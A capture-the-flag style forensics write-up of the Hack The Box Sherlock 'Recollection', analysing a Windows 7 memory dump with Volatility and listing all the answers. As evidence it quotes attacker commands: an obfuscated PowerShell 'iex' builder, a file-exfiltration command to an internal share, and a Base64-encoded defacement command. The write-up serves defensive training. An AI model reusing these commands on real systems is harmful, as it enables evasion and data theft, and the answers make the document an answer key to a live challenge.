# Recollection: Memory Forensics Analysis

🌎 **English** | [Español](README.es.md)

Writeup of the Hack The Box Sherlock **Recollection** (Blue Team / DFIR).

| | |
|---|---|
| **Platform** | Hack The Box, Sherlocks |
| **Difficulty** | Easy |
| **Category** | Memory forensics |
| **Status** | Retired |
| **Solved** | December 17, 2026 (18 of 18 questions) |
| **Evidence** | `recollection.bin` (RAM dump, 4.8 GB) |

> ⚠️ This document contains all the answers.

## Case summary

A member of the security team was running tests on a machine with an old operating system, which is suspected to have been compromised. The only evidence available is a dump of its RAM.

The analysis showed that on the host `USER-PC` (Windows 7 SP1):

- PowerShell was used with **obfuscated** and **Base64-encoded** commands.
- There was an attempt to copy `Confidential.txt` to another host on the internal network, which **failed**.
- There was an attempt to create a file with the message `hacked by mafia`, which also **returned an error**.
- A malicious executable located in `Downloads` was launched from the console.
- A second executable **mimicked the name** of a Windows process.

## Tools

| Tool | Purpose |
|---|---|
| Volatility 2.6 | Memory dump analysis |
| `strings`, `grep` | Text search across the dump |
| `base64` | Command decoding |
| VirusTotal | Malware lookup by hash |

I chose Volatility 2 because the target is an old system, and its `clipboard` and `consoles` plugins work very well on Windows 7.

## Evidence preparation

```bash
7z x recollection.zip
sha256sum recollection.bin
```

```
a3e2f3a39beee513246494604b529c0a318c981148c58eb4a2fb7591ade786f7  recollection.bin
```

The hash makes it possible to prove that the evidence was not modified during the analysis.

![Extraction and hash](img/01-extraction-hash.png)

---

## Analysis

### 1 & 2. Operating system and dump date

**Why:** Windows lays out memory differently in each version. Without the right profile, Volatility cannot interpret the data.

```bash
vol2 -f recollection.bin imageinfo
```

![imageinfo](img/02-imageinfo.png)

- **Operating system:** `Windows 7` (profile `Win7SP1x64`)
- **Dump date:** `2022-12-19 16:07:30` UTC

The tool also suggests Server 2008 R2, because it shares practically the same kernel. Windows 7 is consistent with the scenario.

### 3. Command copied to the clipboard

**Why:** copied text stays in RAM until something else replaces it.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 clipboard
```

![Clipboard](img/03-clipboard.png)

**Answer:** `(gv '*MDR*').naMe[3,11,2]-joIN''`

### 4. Hidden cmdlet

| Part | What it does |
|---|---|
| `gv '*MDR*'` | `Get-Variable`: finds the variable `MaximumDriveCount` |
| `.naMe[3,11,2]` | Takes characters 3, 11 and 2 of the name, counting from zero: `i`, `e`, `x` |
| `-joIN''` | Joins them: `iex` |

`iex` is the alias of **`Invoke-Expression`**, which runs any text as code. Building it letter by letter keeps the word from appearing in plain sight, where a simple rule could detect it. The console recovered in the next step shows the output `iex`, which confirms this.

### 5 & 6. Exfiltration attempt

**Why:** `consoles` recovers the typed commands **and the system's response**, so it also reveals whether they worked.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 consoles | tee consoles.txt
grep -i -A 8 "confidential" consoles.txt
```

![consoles output](img/04-consoles.png)

![Exfiltration and Base64](img/05-exfiltration-base64.png)

- **Command:** `type C:\Users\Public\Secret\Confidential.txt > \\192.168.0.171\pulice\pass.txt`
- **Was the file exfiltrated?** `No`. The system replied `The network path was not found`.

The destination is an IP address on the **same internal network**, so that host should be investigated as well.

### 7. File the attacker tried to create

**Why:** `-e` is short for `-EncodedCommand`, which takes a Base64 command. Base64 is not encryption and can be reversed directly.

```bash
echo 'ZWNobyAiaGFja2VkIGJ5IG1hZmlhIiA+ICJDOlxVc2Vyc1xQdWJsaWNcT2ZmaWNlXHJlYWRtZS50eHQi' | base64 -d
```

```
echo "hacked by mafia" > "C:\Users\Public\Office\readme.txt"
```

**Answer:** `C:\Users\Public\Office\readme.txt`

The first attempt failed. PowerShell expects UTF-16 text and this was encoded as plain text, which is why the console shows an error with `????????`.

### 8. Host name

**Why:** it is configuration data, stored in the `SYSTEM` registry hive.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 printkey -K "ControlSet001\Control\ComputerName\ComputerName"
```

![Host name](img/06-hostname.png)

**Answer:** `USER-PC`

### 9. User accounts

**Why:** local accounts are stored in the `SAM` hive. `hashdump` lists one per line.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 hashdump
```

**Answer:** `3`. The hashes are omitted on purpose.

### 10. Location of `passwords.txt`

**Why:** `filescan` searches memory for the objects of files opened by the system.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 filescan > filescan.txt
grep -i "passwords.txt" filescan.txt
```

![passwords.txt](img/07-passwords.png)

**Answer:** `\Device\HarddiskVolume2\Users\user\AppData\Local\Microsoft\Edge\User Data\ZxcvbnData\3.0.0.0\passwords.txt`

**False positive:** judging by the `ZxcvbnData` folder, this is the dictionary of common passwords that Edge uses to measure password strength. These are not stolen credentials.

### 11. Malicious executable

The last command in the console runs a file from `Downloads` whose name is its own hash.

```bash
grep -oP '[a-f0-9]{64}' consoles.txt | sort -u
```

![SHA-256](img/08-sha256.png)

**Answer:** `b0ad704122d9cffddd57ec92991a1e99fc1ac02d5b4d8fd31720978c02635cb1`

### 12 & 13. Imphash and creation date

**Why:** the hash allows a VirusTotal lookup **without uploading the file**. The imphash is calculated from the functions the program imports and helps find variants of the same malware.

![VirusTotal](img/09-virustotal.png)

- **Imphash:** `d3b592cd9481e4f053b5362e22d61595`
- **Creation time:** `2022-06-22 11:49:04` UTC

This is the compilation date declared by the executable, not the date it reached the host, and it could be forged.

### 14. Local IP address

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 netscan
```

![netscan](img/10-netscan.png)

**Answer:** `192.168.0.104`

### 15. PowerShell parent process

**Why:** PowerShell is legitimate. What gives it context is **which process launched it**.

```bash
vol2 -f recollection.bin --profile=Win7SP1x64 pstree | tee pstree.txt
grep -iE "explorer|cmd.exe|powershell" pstree.txt
```

![pstree](img/11-pstree.png)

```
explorer.exe (2032)
├── cmd.exe (4052)
│   └── powershell.exe (3532)   <- malicious commands
└── powershell.exe (3688)
```

**Answer:** `cmd.exe`

### 16. Email address used

**Why:** text typed into a web form can remain in the browser's memory.

```bash
strings recollection.bin | grep -oiE '[a-z0-9._%+-]+@(gmail|yahoo|hotmail|outlook)\.com' | sort | uniq -c | sort -nr
```

![Emails](img/12-emails.png)

**Answer:** `mafia_code1337@gmail.com`. The alias matches the message `hacked by mafia`.

### 17. SIEM searched for

**Why:** web searches are written in the URL, in the `q=` parameter.

```bash
strings recollection.bin | grep -oiE '(bing|google)\.com/search\?[^ "]*' | grep -oiE '[?&]q=[^&]+' | sort | uniq -c | sort -nr | head -30
```

![Searches](img/13-searches.png)

**Answer:** `Wazuh`, based on the search `install wazuh agent windows`.

Not every entry was typed by a person: several look like automatic suggestions from the search engine.

### 18. Executable mimicking a Microsoft binary

```bash
grep -iE "Downloads.*\.exe" filescan.txt
```

![csrsss.exe](img/14-csrsss.png)

**Answer:** `csrsss.exe`, with an extra "s". The legitimate file is `csrss.exe`, located in `C:\Windows\System32`, not in `Downloads`.

---

## Timeline (UTC)

| Date and time | Event | Source |
|---|---|---|
| 2022-06-22 11:49:04 | Malware compiled | VirusTotal |
| 2022-12-19 14:26:43 | First seen in the wild | VirusTotal |
| 2022-12-19 15:33:13 | `explorer.exe` starts | pstree |
| 2022-12-19 15:40:08 | `cmd.exe` is opened | pstree |
| 2022-12-19 15:43:39 | PowerShell is opened from `explorer.exe` | pstree |
| 2022-12-19 15:44:44 | PowerShell is opened from `cmd.exe` | pstree |
| Between 15:44:44 and 16:07:30 | Exfiltration attempt, Base64 commands and malware launch | consoles |
| 2022-12-19 16:07:30 | Memory captured | imageinfo |

## Indicators of Compromise (IoCs)

| Type | Value |
|---|---|
| SHA-256 | `b0ad704122d9cffddd57ec92991a1e99fc1ac02d5b4d8fd31720978c02635cb1` |
| SHA-1 | `d4702c8d69901b7a3bce553921d6f1488ee177d9` |
| MD5 | `a30321ef61b1ffedb24adeb49cc8ef9c` |
| Imphash | `d3b592cd9481e4f053b5362e22d61595` |
| File | `csrsss.exe9541153d0e2cd21bdae11591f6be48407f896b75e1320628346b03.exe` |
| File | `C:\Users\Public\Office\readme.txt` |
| Internal destination IP | `192.168.0.171` |
| Email | `mafia_code1337@gmail.com` |

## MITRE ATT&CK

| Technique | ID | Evidence |
|---|---|---|
| PowerShell | T1059.001 | Console commands |
| Windows Command Shell | T1059.003 | `cmd.exe` as the source of PowerShell |
| Command Obfuscation | T1027.010 | Building `iex` and using Base64 |
| Match Legitimate Name or Location | T1036.005 | `csrsss.exe` |
| Data from Local System | T1005 | Reading `Confidential.txt` |
| Exfiltration Over Alternative Protocol | T1048 | Failed attempt over a network share |

## Conclusions

1. **The observed exfiltration attempt failed.** This does not rule out other attempts that left no trace in memory.
2. **Possible internal scope.** The destination `192.168.0.171` should be examined.
3. **Likely malware source.** The searches for `malwarebazaar` and `7 zip`, together with the files named after their hash, suggest it was downloaded from a public sample repository. This is a **hypothesis**, not a proven fact.

### Limitations

Only RAM was available. Confirming when the files arrived and whether there was persistence would require the disk, the event logs and the network traffic.

### Recommendations

- Isolate `USER-PC` and analyze `192.168.0.171`.
- Search for the IoCs across the rest of the network.
- Replace Windows 7, which is no longer supported.
- Enable PowerShell logging (Script Block Logging, event 4104) where the system allows it.

## What I learned

- Identifying the profile of a memory dump and analyzing it with Volatility.
- Recognizing and reversing PowerShell obfuscation.
- Using process relationships to give context to an activity.
- Telling a real finding from a false positive, and a fact from a hypothesis.

![Sherlock solved](img/15-solved.png)
